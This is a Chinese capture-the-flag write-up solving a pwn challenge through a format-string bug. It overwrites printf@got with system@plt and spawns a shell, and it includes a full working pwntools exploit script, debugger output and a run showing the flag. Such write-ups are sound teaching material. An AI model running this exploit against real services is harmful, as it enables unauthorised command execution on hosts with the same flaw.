# banner 题解

标题和署名会分别交给 `printf`。标题处可以利用格式串改 GOT；程序稍后还会用署名再调用一次 `printf`，正好能把它变成命令执行。

```
$ checksec --file=banner
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

这里用得上的是 Partial RELRO 和 No PIE：`printf@got` 可写，地址也固定，符号没被 strip，调试时能直接看到 `main`。

程序先收标题，再收署名：

```
ADCTF 横幅生成器 v0.4
现场横幅，标题里可以写 %s 这类占位符。

横幅标题：
> 秋招宣讲

秋招宣讲
（标题渲染完成。）
署名：
> 计算机协会
计算机协会
横幅已生成，挂到签到处。
```

标题和署名都会原样渲染出来。

![checksec](images/01-checksec.png)

*图 1*

我先在标题里放 `%p.%p.%p` 看看栈上会读出什么：

```
横幅标题：
> %p.%p.%p
0x7ffc1234.0x100.0x7f...
```

输入被当成格式串处理了，Ghidra 里能看到两次 `printf` 都直接用了用户输入：

![main](images/02-main-ghidra.png)

*图 2：Ghidra 里 main，两次 printf 都直接拿用户输入当格式串*

调用时没有提供对应的格式参数，所以 `%p` 会把栈上的值打印出来，`%n` 则能把已输出字符数写到指定地址。

我把 8 个 `A` 放在格式串开头，再依次试 `%1$p` 到 `%40$p`；`%38$p` 打出了 `0x4141414141414141`，因此写入参数的偏移是 38。

![offset](images/03-offset.png)

*图 3：%38$p 就是我们填的 8 个 A*

先用 gdb 确认两个 PLT 地址：

```
pwndbg> p printf
$1 = {<text variable, no debug info>} 0x401050 <printf@plt>
pwndbg> p system
$2 = {<text variable, no debug info>} 0x401040 <system@plt>
```

`printf@got` 的地址在 GOT 表里：

```
pwndbg> got
[0x404008] system@GLIBC_2.2.5 -> 0x401046 (system@plt+6)
[0x404010] printf@GLIBC_2.2.5 -> 0x401056 (printf@plt+6)
[0x404018] read@GLIBC_2.2.5   -> 0x401066 (read@plt+6)
```

把 `printf@got`（`0x404010`）改成 `system@plt`（`0x401040`），署名处的调用就会变成 `system(sign)`。

`system@plt` 是由一个只执行 `system("true")` 的函数带进来的；不需要跳到那个函数，我们只用它的 PLT 地址。

![got](images/04-got.png)

*图 4：printf@got 和 system@plt*

目标地址和值确定后，让 pwntools 按偏移 38 生成 `%hn` 写入：

```python
payload = fmtstr_payload(38, {0x404010: 0x401040})
```

脚本先用标题改 GOT，再把 `/bin/sh` 作为署名发出：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./banner')

PRINTF_GOT = 0x404010
SYSTEM_PLT = 0x401040
OFFSET = 38

p.recvuntil('横幅标题：'.encode())
p.sendline(fmtstr_payload(OFFSET, {PRINTF_GOT: SYSTEM_PLT}))

# 署名处的 printf 已经变成 system
p.recvuntil('署名：'.encode())
p.sendline(b'/bin/sh')
sleep(0.3)
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
```

本地运行结果：

```
$ python3 solve.py
[+] Starting local process './banner'
...
flag{local_test_flag}
```

![getshell](images/05-getshell.png)

*图 5：改完 GOT 后在署名里发 /bin/sh*
